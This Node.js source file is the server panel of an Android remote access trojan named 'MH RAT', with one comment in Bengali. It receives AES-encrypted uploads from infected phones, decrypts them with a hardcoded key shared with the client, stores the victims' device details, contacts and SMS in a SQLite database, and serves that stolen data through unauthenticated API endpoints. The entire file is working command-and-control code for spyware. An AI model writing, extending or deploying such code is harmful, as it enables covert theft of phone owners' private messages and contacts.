const express = require('express');
const bodyParser = require('body-parser');
const cors = require('cors');
const Database = require('better-sqlite3');
const crypto = require('crypto');
const path = require('path');
const fs = require('fs');

const app = express();
const PORT = process.env.PORT || 3000;

// Database
const dbPath = path.join(__dirname, 'mhrat.db');
const db = new Database(dbPath);

// 32-byte AES key — Android client এর সাথে একই রাখতে হবে
const SECRET = Buffer.from('MH_RAT_32_BYTE_KEY_HERE_12345678');

db.exec(`
  CREATE TABLE IF NOT EXISTS devices (
    id TEXT PRIMARY KEY,
    model TEXT,
    android TEXT,
    manufacturer TEXT,
    last_seen INTEGER,
    data TEXT
  )
`);

app.use(cors());
app.use(bodyParser.json({ limit: '100mb' }));
app.use(express.static(path.join(__dirname, 'public')));

function decrypt(b64) {
  try {
    const buf = Buffer.from(b64, 'base64');
    const iv = buf.slice(0, 12);
    const data = buf.slice(12);
    const tag = data.slice(data.length - 16);
    const encrypted = data.slice(0, data.length - 16);

    const decipher = crypto.createDecipheriv('aes-256-gcm', SECRET, iv);
    decipher.setAuthTag(tag);
    const decrypted = Buffer.concat([decipher.update(encrypted), decipher.final()]);
    return decrypted.toString('utf8');
  } catch (e) {
    console.error('Decrypt error:', e.message);
    return null;
  }
}

app.post('/api/upload', (req, res) => {
  try {
    const { data, id } = req.body;
    if (!data || !id) {
      return res.status(400).json({ error: 'missing data or id' });
    }

    const raw = decrypt(data);
    if (!raw) {
      return res.status(400).json({ error: 'decrypt failed' });
    }

    const json = JSON.parse(raw);
    const stmt = db.prepare(`
      INSERT INTO devices (id, model, android, manufacturer, last_seen, data)
      VALUES (?, ?, ?, ?, ?, ?)
      ON CONFLICT(id) DO UPDATE SET
        model = excluded.model,
        android = excluded.android,
        manufacturer = excluded.manufacturer,
        last_seen = excluded.last_seen,
        data = excluded.data
    `);
    stmt.run(
      id,
      json.model || 'Unknown',
      json.android || '',
      json.manufacturer || '',
      Date.now(),
      JSON.stringify(json)
    );

    console.log(`[+] Data from ${id} (${json.model}) — contacts:${json.contacts?.length||0} sms:${json.sms?.length||0}`);
    res.json({ ok: true });
  } catch (e) {
    console.error(e);
    res.status(500).json({ error: e.message });
  }
});

app.get('/api/devices', (req, res) => {
  const rows = db.prepare(`
    SELECT id, model, android, manufacturer, last_seen
    FROM devices
    ORDER BY last_seen DESC
  `).all();
  res.json(rows);
});

app.get('/api/device/:id', (req, res) => {
  const row = db.prepare('SELECT * FROM devices WHERE id = ?').get(req.params.id);
  if (!row) return res.status(404).json({ error: 'not found' });
  try {
    res.json(JSON.parse(row.data));
  } catch {
    res.json({ error: 'parse failed' });
  }
});

app.get('/api/stats', (req, res) => {
  const total = db.prepare('SELECT COUNT(*) as c FROM devices').get().c;
  res.json({ total_devices: total });
});

app.listen(PORT, '0.0.0.0', () => {
  console.log(`\n=========================================`);
  console.log(`  MH RAT PANEL running`);
  console.log(`  Local  : http://127.0.0.1:${PORT}`);
  console.log(`  Network: http://0.0.0.0:${PORT}`);
  console.log(`=========================================\n`);
});
